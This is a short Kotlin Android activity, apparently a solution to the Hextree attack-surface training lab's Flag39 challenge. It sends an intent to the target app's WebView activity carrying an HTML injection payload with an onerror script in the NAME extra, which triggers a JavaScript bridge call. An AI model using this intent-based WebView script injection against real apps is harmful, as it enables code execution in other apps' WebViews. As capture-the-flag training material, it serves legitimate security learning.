package com.example.gghhj

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.os.Bundle

class Flag39 : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val intent = Intent().apply {
            component = ComponentName(
                "io.hextree.attacksurface",
                "io.hextree.attacksurface.webviews.Flag39WebViewsActivity"
            )
        }
        intent.putExtra("NAME","<img src=x onerror=hextree.success()>")
        startActivity(intent)
    }
}
